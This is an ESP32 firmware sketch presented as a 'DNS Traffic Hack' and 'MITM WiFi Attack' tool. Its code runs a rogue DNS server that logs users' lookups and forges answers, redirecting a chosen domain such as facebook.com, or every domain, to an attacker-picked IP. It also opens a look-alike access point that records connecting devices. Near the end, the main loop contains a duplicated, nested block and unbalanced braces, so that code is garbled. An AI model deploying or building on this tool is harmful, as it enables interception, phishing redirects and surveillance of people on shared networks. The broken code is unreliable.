/*
 * ezzi54 DNS Monitor & Traffic Control v3.1 (ESP32-S3)
 * Main menu: 1=DNS Traffic Hack, 2=MITM WiFi Attack
 * DNS mode: full monitor + redirect + cache + fallback + logs
 * MITM mode: scan, connect STA, open SoftAP, log clients + DNS
 */

#include <WiFi.h>
#include <WiFiUdp.h>
#include <Preferences.h>
#include <map>

#define DNS_PORT 53
#define SERIAL_BAUD 115200
#define CACHE_TTL_MS 300000UL
#define CACHE_MAX_SIZE 80
#define UPSTREAM_TIMEOUT_MS 2000

IPAddress PRIMARY_DNS;
IPAddress FALLBACK_DNS(8, 8, 8, 8);
IPAddress FALLBACK_DNS2(1, 1, 1, 1);

WiFiUDP udp;
WiFiUDP upstreamUdp;
Preferences prefs;

String currentSSID = "";
String currentPass = "";
bool wifiConnected = false;
unsigned long bootTime = 0;

int mode = 0;
String targetDomain = "";
IPAddress targetIP;
String catchAllDomain = "";
IPAddress catchAllIP;
bool catchAllResolved = false;

// MITM state
String mitmAPName = "ezzi54-MITM";
String mitmAPPass = "12345678";
bool mitmActive = false;

// ====== Logging ======
void logInfo(const String &msg) { Serial.printf("[INFO][%lu] %s\n", millis(), msg.c_str()); }
void logError(const String &msg) { Serial.printf("[ERROR][%lu] %s\n", millis(), msg.c_str()); }
void logWarn(const String &msg) { Serial.printf("[WARN][%lu] %s\n", millis(), msg.c_str()); }
void logSuccess(const String &msg) { Serial.printf("[OK][%lu] %s\n", millis(), msg.c_str()); }
void logDNS(const String &msg) { Serial.printf("[DNS][%lu] %s\n", millis(), msg.c_str()); }

String wifiStatusToString(wl_status_t st) {
  switch (st) {
    case WL_IDLE_STATUS:     return "IDLE";
    case WL_NO_SSID_AVAIL:   return "NO_SSID_AVAIL (SSID not found or 5GHz only)";
    case WL_SCAN_COMPLETED:  return "SCAN_COMPLETED";
    case WL_CONNECTED:       return "CONNECTED";
    case WL_CONNECT_FAILED:  return "CONNECT_FAILED (wrong password or MAC blocked)";
    case WL_CONNECTION_LOST: return "CONNECTION_LOST";
    case WL_DISCONNECTED:    return "DISCONNECTED (general failure)";
    default:                 return "UNKNOWN";
  }
}

// ====== WiFi Scan ======
int scanNetworksPrint() {
  logInfo("Starting WiFi scan (2.4GHz)...");
  int n = WiFi.scanNetworks(false, false);
  if (n < 0) { logError("WiFi scan failed. Code: " + String(n)); return 0; }
  if (n == 0) { logWarn("No networks found in range."); return 0; }

  Serial.println();
  Serial.println("======================================================");
  Serial.println("Available Networks (2.4GHz):");
  Serial.println("------------------------------------------------------");
  Serial.println("#   SSID                       RSSI  CH  ENC");
  Serial.println("------------------------------------------------------");
  for (int i = 0; i < n; i++) {
    String ssid = WiFi.SSID(i);
    if (ssid.length() == 0) ssid = "(hidden)";
    int rssi = WiFi.RSSI(i);
    int ch = WiFi.channel(i);
    wifi_auth_mode_t enc = WiFi.encryptionType(i);
    String encStr = (enc == WIFI_AUTH_OPEN) ? "OPEN" : "WPA/WPA2";
    Serial.printf("%-3d %-28s %4d  %2d  %s\n",
                  i + 1, ssid.c_str(), rssi, ch, encStr.c_str());
  }
  Serial.println("======================================================");
  Serial.println();
  return n;
}

// ====== Internet Connectivity Test ======
void testInternetConnectivity() {
  Serial.println("==========================================");
  delay(400);
  Serial.println("Internet Connectivity Test:");
  delay(400);
  Serial.print("   RSSI: "); Serial.println(WiFi.RSSI()); delay(400);

  IPAddress testIP;
  if (WiFi.hostByName("google.com", testIP)) {
    Serial.print("   DNS resolve google.com: OK -> "); Serial.println(testIP);
  } else {
    Serial.println("   DNS resolve google.com: FAIL");
  }
  delay(400);

  WiFiClient c1; c1.setTimeout(2000);
  if (c1.connect(IPAddress(8,8,8,8), 53)) { Serial.println("   TCP connect 8.8.8.8:53: OK"); c1.stop(); }
  else Serial.println("   TCP connect 8.8.8.8:53: FAIL");
  delay(400);

  WiFiClient c2; c2.setTimeout(2000);
  if (c2.connect(IPAddress(1,1,1,1), 53)) { Serial.println("   TCP connect 1.1.1.1:53: OK"); c2.stop(); }
  else Serial.println("   TCP connect 1.1.1.1:53: FAIL");
  delay(400);

  Serial.println("==========================================");
  delay(400);
  Serial.println();
}

// ====== DNS Cache ======
struct CacheEntry { String domain; IPAddress ip; unsigned long timestamp; };
std::map<String, CacheEntry> dnsCache;

bool cacheLookup(const String &domain, IPAddress &outIP) {
  auto it = dnsCache.find(domain);
  if (it == dnsCache.end()) return false;
  if (millis() - it->second.timestamp > CACHE_TTL_MS) { dnsCache.erase(it); return false; }
  outIP = it->second.ip; return true;
}
void cacheStore(const String &domain, IPAddress ip) {
  if (dnsCache.size() >= CACHE_MAX_SIZE) {
    auto oldest = dnsCache.begin();
    for (auto it = dnsCache.begin(); it != dnsCache.end(); ++it)
      if (it->second.timestamp < oldest->second.timestamp) oldest = it;
    dnsCache.erase(oldest);
  }
  CacheEntry e; e.domain = domain; e.ip = ip; e.timestamp = millis();
  dnsCache[domain] = e;
}

// ====== Output ======
void printBanner() {
  Serial.println();
  Serial.println("  ███████╗███████╗███████╗██╗███████╗███████╗");
  Serial.println("  ██╔════╝╚══███╔╝╚══███╔╝██║██╔════╝██╔════╝");
  Serial.println("  █████╗    ███╔╝   ███╔╝ ██║███████╗███████╗");
  Serial.println("  ██╔══╝   ███╔╝   ███╔╝  ██║╚════██║╚════██║");
  Serial.println("  ███████╗███████╗███████╗██║███████║███████║");
  Serial.println("  ╚══════╝╚══════╝╚══════╝╚═╝╚══════╝╚══════╝");
  Serial.println("        DNS MONITOR & TRAFFIC CONTROL v3.1");
  Serial.println();
}

void printMainMenu() {
  Serial.println("+------------------------------------------+");
  Serial.println("|        Select Main Feature:              |");
  Serial.println("|  1 = DNS Traffic Hack                    |");
  Serial.println("|  2 = MITM WiFi Attack                    |");
  Serial.println("+------------------------------------------+");
  Serial.println("Type 1 or 2 and press Enter:");
}

void printDNSMenu() {
  Serial.println("+------------------------------------------+");
  Serial.println("|        Select DNS Operating Mode:        |");
  Serial.println("|  1 = Monitor traffic only                |");
  Serial.println("|  2 = Redirect one domain to another      |");
  Serial.println("|  3 = Redirect all domains to one target  |");
  Serial.println("|  4 = Cancel redirect (back to monitor)   |");
  Serial.println("+------------------------------------------+");
  Serial.println("Type the number and press Enter (or 'scan' / 'test' / 'menu'):");
}

void printStatus() {
  Serial.println("System Status:");
  Serial.print("   WiFi STA: "); Serial.println(wifiConnected ? "CONNECTED" : "NOT CONNECTED");
  if (wifiConnected) {
    Serial.print("   IP(STA): "); Serial.println(WiFi.localIP());
    Serial.print("   Gateway: "); Serial.println(WiFi.gatewayIP());
    Serial.print("   SSID: "); Serial.println(currentSSID);
    Serial.print("   RSSI: "); Serial.println(WiFi.RSSI());
    Serial.print("   PRIMARY_DNS: "); Serial.println(PRIMARY_DNS);
  }
  if (mitmActive) {
    Serial.print("   AP SSID: "); Serial.println(mitmAPName);
    Serial.print("   AP IP: "); Serial.println(WiFi.softAPIP());
  }
  Serial.print("   DNS Cache size: "); Serial.println(dnsCache.size());
  Serial.print("   Uptime: "); Serial.print((millis() - bootTime) / 1000); Serial.println(" s");
  Serial.print("   Current mode: ");
  switch (mode) {
    case 1: Serial.println("1 (Monitor)"); break;
    case 2: Serial.print("2 (Redirect "); Serial.print(targetDomain);
            Serial.print(" -> "); Serial.println(targetIP); break;
    case 3: Serial.print("3 (Catch-All -> "); Serial.print(catchAllDomain);
            Serial.print(" / "); Serial.println(catchAllIP); break;
    default: Serial.println("Not set");
  }
  Serial.println();
}

// ====== WiFi helpers ======
String readSerialLine() {
  while (!Serial.available()) delay(10);
  String s = Serial.readStringUntil('\n'); s.trim();
  return s;
}

void requestWiFiCredentials() {
  Serial.println("Enter WiFi credentials:");
  Serial.println("SSID:");
  String ssid = readSerialLine();
  if (ssid.length() == 0) { logError("SSID is empty!"); return; }
  Serial.println("Password:");
  String pass = readSerialLine();
  prefs.putString("ssid", ssid);
  prefs.putString("pass", pass);
  currentSSID = ssid; currentPass = pass;
  logSuccess("WiFi credentials saved!");
}

bool connectWiFi() {
  Serial.println("\nConnecting to WiFi...");
  WiFi.disconnect(true); delay(200);
  WiFi.mode(WIFI_STA);
  WiFi.begin(currentSSID.c_str(), currentPass.c_str());
  int tries = 0;
  while (WiFi.status() != WL_CONNECTED && tries < 30) { delay(500); Serial.print("."); tries++; }
  wl_status_t st = WiFi.status();
  if (st == WL_CONNECTED) {
    wifiConnected = true;
    logSuccess("Connected successfully!");
    PRIMARY_DNS = WiFi.gatewayIP();
    Serial.print("IP: "); Serial.println(WiFi.localIP());
    Serial.print("Gateway: "); Serial.println(WiFi.gatewayIP());
    Serial.print("PRIMARY_DNS (auto): "); Serial.println(PRIMARY_DNS);
    Serial.print("RSSI: "); Serial.println(WiFi.RSSI());
    Serial.print("MAC: "); Serial.println(WiFi.macAddress());
    Serial.println("------------------------------------------");
    Serial.println("Set DNS on your phone/router to:");
    Serial.println(WiFi.localIP());
    Serial.println("------------------------------------------\n");
    if (!udp.begin(DNS_PORT)) logError("Failed to start UDP on port 53!");
    else logInfo("UDP DNS ready on port 53");
    if (!upstreamUdp.begin(0)) logError("Failed to start upstreamUdp!");
    else logInfo("upstreamUdp ready on random port");
    testInternetConnectivity();
    return true;
  } else {
    wifiConnected = false;
    logError("Connection failed! Reason: " + wifiStatusToString(st));
    scanNetworksPrint();
    Serial.println("Type 'reset' then Enter to clear credentials, or 'scan' to retry.");
    return false;
  }
}

// ====== DNS ======
String parseDomainName(uint8_t* buf, int len) {
  if (len < 13) return "";
  int pos = 12; String domain = "";
  while (pos < len) {
    uint8_t labelLen = buf[pos];
    if (labelLen == 0) break;
    if (labelLen > 63) return "";
    pos++;
    if (pos + labelLen > len) return "";
    for (int i = 0; i < labelLen; i++) domain += (char)buf[pos + i];
    domain += ".";
    pos += labelLen;
  }
  if (domain.endsWith(".")) domain.remove(domain.length() - 1);
  return domain;
}

uint16_t getQueryType(uint8_t* buf, int len) {
  int pos = 12;
  while (pos < len) {
    uint8_t l = buf[pos];
    if (l == 0) { pos++; break; }
    if (l & 0xC0) { pos += 2; break; }
    pos += 1 + l;
  }
  if (pos + 2 > len) return 0;
  return (buf[pos] << 8) | buf[pos + 1];
}

void sendDNSResponse(uint8_t* query, int queryLen, IPAddress ip) {
  uint8_t response[512]; int pos = 0;
  memcpy(response, query, queryLen); pos = queryLen;
  response[2] = 0x81; response[3] = 0x80;
  response[6] = 0x00; response[7] = 0x01;
  response[pos++] = 0xC0; response[pos++] = 0x0C;
  response[pos++] = 0x00; response[pos++] = 0x01;
  response[pos++] = 0x00; response[pos++] = 0x01;
  response[pos++] = 0x00; response[pos++] = 0x00;
  response[pos++] = 0x00; response[pos++] = 0x3C;
  response[pos++] = 0x00; response[pos++] = 0x04;
  response[pos++] = ip[0]; response[pos++] = ip[1];
  response[pos++] = ip[2]; response[pos++] = ip[3];
  udp.beginPacket(udp.remoteIP(), udp.remotePort());
  udp.write(response, pos);
  udp.endPacket();
}

bool forwardDNSOverTCP(uint8_t* query, int queryLen, IPAddress dnsServer) {
  WiFiClient client; client.setTimeout(2000);
  if (!client.connect(dnsServer, 53)) return false;
  uint8_t lenBuf[2]; lenBuf[0] = (queryLen >> 8) & 0xFF; lenBuf[1] = queryLen & 0xFF;
  client.write(lenBuf, 2); client.write(query, queryLen);
  unsigned long t0 = millis();
  while (client.available() < 2 && millis() - t0 < 2000) delay(1);
  if (client.available() < 2) { client.stop(); return false; }
  uint8_t rlenBuf[2]; client.read(rlenBuf, 2);
  int rlen = (rlenBuf[0] << 8) | rlenBuf[1];
  if (rlen <= 0 || rlen > 512) { client.stop(); return false; }
  uint8_t response[512]; int got = 0; t0 = millis();
  while (got < rlen && millis() - t0 < 2000) {
    if (client.available()) response[got++] = client.read(); else delay(1);
  }
  client.stop();
  if (got < rlen) return false;
  udp.beginPacket(udp.remoteIP(), udp.remotePort());
  udp.write(response, rlen);
  udp.endPacket();
  return true;
}

void forwardDNSQuery(uint8_t* query, int queryLen) {
  if (!forwardDNSOverTCP(query, queryLen, PRIMARY_DNS)) {
    if (!forwardDNSOverTCP(query, queryLen, FALLBACK_DNS)) {
      forwardDNSOverTCP(query, queryLen, FALLBACK_DNS2);
    }
  }
}

// ====== DNS Mode ======
void selectDNSMode() {
  while (true) {
    printDNSMenu();
    String choice = readSerialLine();
    String lc = choice; lc.toLowerCase();
    if (lc == "scan") { scanNetworksPrint(); continue; }
    if (lc == "test") { testInternetConnectivity(); continue; }
    if (lc == "menu") { printMainMenu(); return; }
    if (choice == "1") { mode = 1; logSuccess("Mode 1: Monitor only."); return; }
    else if (choice == "2") {
      Serial.println("Enter source domain (e.g. facebook.com):");
      String req = readSerialLine(); if (req.length() == 0) { logError("Empty."); continue; }
      Serial.println("Enter target (IP or domain):");
      String tgt = readSerialLine(); if (tgt.length() == 0) { logError("Empty."); continue; }
      IPAddress ip;
      if (ip.fromString(tgt)) targetIP = ip;
      else { if (!WiFi.hostByName(tgt.c_str(), ip)) { logError("Failed to resolve target."); continue; } targetIP = ip; }
      targetDomain = req; mode = 2;
      logSuccess("Mode 2: " + req + " -> " + targetIP.toString());
      return;
    } else if (choice == "3") {
      Serial.println("Enter target domain/IP (all requests will go here):");
      String tgt = readSerialLine(); if (tgt.length() == 0) { logError("Empty."); continue; }
      IPAddress ip;
      if (ip.fromString(tgt)) { catchAllIP = ip; catchAllDomain = tgt; }
      else { if (!WiFi.hostByName(tgt.c_str(), ip)) { logError("Failed to resolve target."); continue; } catchAllIP = ip; catchAllDomain = tgt; }
      mode = 3; catchAllResolved = true;
      logSuccess("Mode 3: all requests -> " + catchAllDomain + " / " + catchAllIP.toString());
      return;
    } else if (choice == "4") { mode = 1; logSuccess("Redirect cancelled. Mode 1."); return; }
    else logError("Invalid choice.");
  }
}

// ====== MITM Mode ======
void handleWiFiEvent(WiFiEvent_t event, WiFiEventInfo_t info) {
  if (event == ARDUINO_EVENT_WIFI_AP_STACONNECTED) {
    Serial.printf("[MITM][%lu] Client connected: MAC=%02X:%02X:%02X:%02X:%02X:%02X\n",
      millis(),
      info.wifi_ap_staconnected.mac[0], info.wifi_ap_staconnected.mac[1],
      info.wifi_ap_staconnected.mac[2], info.wifi_ap_staconnected.mac[3],
      info.wifi_ap_staconnected.mac[4], info.wifi_ap_staconnected.mac[5]);
  } else if (event == ARDUINO_EVENT_WIFI_AP_STADISCONNECTED) {
    Serial.printf("[MITM][%lu] Client disconnected: MAC=%02X:%02X:%02X:%02X:%02X:%02X\n",
      millis(),
      info.wifi_ap_stadisconnected.mac[0], info.wifi_ap_stadisconnected.mac[1],
      info.wifi_ap_stadisconnected.mac[2], info.wifi_ap_stadisconnected.mac[3],
      info.wifi_ap_stadisconnected.mac[4], info.wifi_ap_stadisconnected.mac[5]);
  }
}

void startMITMMode() {
  mitmActive = true;
  int n = scanNetworksPrint();
  if (n <= 0) { logError("No networks to choose."); return; }

  Serial.println("Select network number to connect (STA):");
  String sel = readSerialLine();
  int idx = sel.toInt() - 1;
  if (idx < 0 || idx >= n) { logError("Invalid number."); return; }

  String targetSSID = WiFi.SSID(idx);
  Serial.println("Enter password for \"" + targetSSID + "\":");
  String targetPass = readSerialLine();

  Serial.println("Enter name for your new AP (e.g. ezzi54-MITM):");
  mitmAPName = readSerialLine();
  if (mitmAPName.length() == 0) mitmAPName = "ezzi54-MITM";

  Serial.println("Enter password for your AP (min 8 chars, or empty for open):");
  mitmAPPass = readSerialLine();
  if (mitmAPPass.length() > 0 && mitmAPPass.length() < 8) {
    logWarn("Password too short, using default 12345678");
    mitmAPPass = "12345678";
  }

  // Connect STA
  currentSSID = targetSSID;
  currentPass = targetPass;
  Serial.println("Connecting STA to " + targetSSID + "...");
  WiFi.mode(WIFI_AP_STA);
  WiFi.begin(targetSSID.c_str(), targetPass.c_str());
  int tries = 0;
  while (WiFi.status() != WL_CONNECTED && tries < 30) { delay(500); Serial.print("."); tries++; }
  if (WiFi.status() != WL_CONNECTED) {
    logError("STA connection failed! Reason: " + wifiStatusToString(WiFi.status()));
    return;
  }
  wifiConnected = true;
  logSuccess("STA connected! IP: " + WiFi.localIP().toString());

  // Start AP
  WiFi.softAP(mitmAPName.c_str(), mitmAPPass.length() > 0 ? mitmAPPass.c_str() : NULL);
  IPAddress apIP = WiFi.softAPIP();
  logSuccess("AP started: " + mitmAPName + " | AP IP: " + apIP.toString());
  Serial.println("Connect any device to this AP. Every client will get an IP from ESP32.");
  Serial.println("Type 'back' to return to main menu.");

  // Start DNS server on AP interface (also)
  udp.begin(DNS_PORT);
  upstreamUdp.begin(0);
  PRIMARY_DNS = WiFi.gatewayIP();

  // Attach event handler
  WiFi.onEvent(handleWiFiEvent);
}

// ====== Setup & Loop ======
void setup() {
  Serial.begin(SERIAL_BAUD);
  unsigned long usbStart = millis();
  while (!Serial && millis() - usbStart < 5000) { delay(10); }
  delay(300);

  bootTime = millis();
  printBanner();

  WiFi.mode(WIFI_STA);
  WiFi.disconnect(true);
  delay(100);

  // Main menu loop
  while (true) {
    printMainMenu();
    String choice = readSerialLine();
    String lc = choice; lc.toLowerCase();

    if (choice == "1") {
      // DNS Traffic Hack mode
      scanNetworksPrint();
      prefs.begin("wifi_cfg", false);
      currentSSID = prefs.getString("ssid", "");
      currentPass = prefs.getString("pass", "");
      if (currentSSID.length() == 0) {
        logWarn("No saved WiFi credentials found.");
        requestWiFiCredentials();
      } else {
        logInfo("Found saved credentials, connecting...");
      }
      if (connectWiFi()) selectDNSMode();
      // بعد العودة من selectDNSMode نعود إلى القائمة الرئيسية
      break;
    } else if (choice == "2") {
      startMITMMode();
      break;
    } else {
      logError("Invalid choice. Enter 1 or 2.");
    }
  }
}

void loop() {
  // أوامر عامة
  if (Serial.available()) {
    String cmd = Serial.readStringUntil('\n'); cmd.trim();
    String lc = cmd; lc.toLowerCase();
    if (lc == "reset") {
      logWarn("Clearing credentials and restarting...");
      prefs.clear(); delay(1000); ESP.restart();
    } else if (lc == "status") printStatus();
    else if (lc == "scan") scanNetworksPrint();
    else if (lc == "test") testInternetConnectivity();
    else if (lc == "menu") { printMainMenu(); }
    else if (lc == "back" && mitmActive) {
      mitmActive = false;
      WiFi.softAPdisconnect(true);
      WiFi.mode(WIFI_STA);
      printMainMenu();
    }
  }

  if (!wifiConnected && !mitmActive) {
    if (WiFi.status() != WL_CONNECTED) {
      delay(5000);
      if (currentSSID.length() > 0) connectWiFi();
      return;
    }
  }

  // DNS server يعمل في الوضعين
  int packetSize = udp.parsePacket();
  if (!packetSize) return;

  uint8_t buf[512];
  int len = udp.read(buf, sizeof(buf));
  if (len < 12) return;

  String domain = parseDomainName(buf, len);
  if (domain.length() == 0) return;

  uint16_t qtype = getQueryType(buf, len);
  IPAddress clientIP = udp.remoteIP();
  unsigned long sec = (millis() - bootTime) / 1000;

  logDNS("[" + String(sec) + "s] [" + clientIP.toString() + "] " + domain + " (type " + String(qtype) + ")");

  if (qtype != 1) { forwardDNSQuery(buf, len); return; }

  if (mode == 1) {
    IPAddress cached;
     if (mode == 1) {
    IPAddress cached;
    if (cacheLookup(domain, cached)) {
      logInfo("Cache Hit: " + cached.toString());
      sendDNSResponse(buf, len, cached);
      return;
    }
    forwardDNSQuery(buf, len);
  } else if (mode == 2) {
    if (domain.equalsIgnoreCase(targetDomain)) {
      logInfo("Redirect -> " + targetIP.toString());
      sendDNSResponse(buf, len, targetIP);
    } else {
      IPAddress cached;
      if (cacheLookup(domain, cached)) {
        logInfo("Cache Hit: " + cached.toString());
        sendDNSResponse(buf, len, cached);
      } else {
        forwardDNSQuery(buf, len);
      }
    }
  } else if (mode == 3) {
    if (catchAllResolved && !domain.equalsIgnoreCase(catchAllDomain)) {
      logInfo("Catch-All -> " + catchAllIP.toString());
      sendDNSResponse(buf, len, catchAllIP);
    } else {
      forwardDNSQuery(buf, len);
    }
  } else {
    forwardDNSQuery(buf, len);
  }
  }
